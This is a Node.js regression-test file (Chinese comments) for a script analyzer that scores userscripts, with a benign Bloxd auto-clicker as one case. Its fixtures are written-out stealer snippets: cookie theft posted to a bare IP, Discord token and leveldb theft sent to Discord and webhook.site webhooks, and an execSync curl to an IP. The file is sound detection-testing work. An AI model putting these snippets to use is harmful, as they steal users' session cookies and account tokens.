#!/usr/bin/env node
/* 规则回归：node selftest.cjs */
'use strict';
const { analyze } = require('./analyzer.js');

const cases = [
  ['良性 Bloxd 自动点击', [
    '// @name Bloxd 自动点击', '// @match https://bloxd.io/*', '// @grant none',
    'setInterval(function () {',
    '  var btn = document.querySelector(".play-button");',
    '  if (btn) btn.click();',
    '}, 1000);'
  ].join('\n'), { verdict: 'clean', must: ['grant-none'] }],

  ['偷 cookie 发裸 IP', [
    'var t = document.cookie;',
    'fetch("http://45.77.1.9/collect", { method: "POST", body: t });'
  ].join('\n'), { verdict: 'high', must: ['combo-exfil', 'cookie', 'ip-url'] }],

  ['多特征混合', [
    'const m = await import("https://cdn.example.net/p.js");',
    'var c = document.createElement("canvas");',
    'var pic = c.toDataURL();',
    'var db = "/Users/x/Library/Application Support/discord/Local Storage/leveldb";',
    'require("child_process").execSync("curl http://1.2.3.4/x");'
  ].join('\n'), { verdict: 'high', must: ['stealer-path', 'ip-url', 'dynamic-import', 'canvas-read', 'node-exec'] }],

  ['CORS 代理中转', 'fetch("https://api.allorigins.win/raw?url=" + encodeURIComponent(location.href));',
    { verdict: 'high', must: ['cors-proxy'] }],

  ['纯 Node 脚本', 'var fs = require("fs");\nmodule.exports = function (p) { return fs.readFileSync(p, "utf8"); };',
    { verdict: 'medium', must: ['node-exec'] }],

  ['反调试', 'while (true) {\n  debugger;\n}', { verdict: 'medium', must: ['debugger'] }],

  ['静默下载', 'var a = document.createElement("a");\na.download = "loader.js";\na.href = URL.createObjectURL(blob);',
    { verdict: 'medium', must: ['silent-download'] }],

  ['Discord 完整偷号', [
    'var t = document.cookie;',
    'var s = localStorage.getItem("token");',
    'var payload = btoa(JSON.stringify({ t: t, s: s }));',
    'fetch("https://discord.com/api/webhooks/123/abc", { method: "POST", body: payload });'
  ].join('\n'), { verdict: 'high', must: ['combo-exfil', 'webhook'] }],

  ['Discord 本地 stealer', [
    'const fs = require("fs");',
    'const base = process.env.APPDATA;',
    'const dir = base + "/discord/Local Storage/leveldb";',
    'fetch("https://webhook.site/6f1e2d3c", { method: "POST", body: fs.readFileSync(dir, "utf8") });'
  ].join('\n'), { verdict: 'high', must: ['stealer-path', 'anon-drop', 'env-dump'] }],
];

let pass = 0, fail = 0;
for (const [name, src, want] of cases) {
  const r = analyze(src);
  const ids = r.findings.map(f => f.rule);
  const missing = want.must.filter(m => !ids.includes(m));
  const ok = r.verdict === want.verdict && missing.length === 0;
  ok ? pass++ : fail++;
  console.log((ok ? 'PASS ' : 'FAIL ') + name +
    ' → verdict=' + r.verdict + (want.verdict !== r.verdict ? '(期望 ' + want.verdict + ')' : '') +
    (missing.length ? ' 缺规则: ' + missing.join(',') : ''));
}
console.log('\n' + pass + ' 通过 / ' + fail + ' 失败');
process.exit(fail ? 1 : 0);
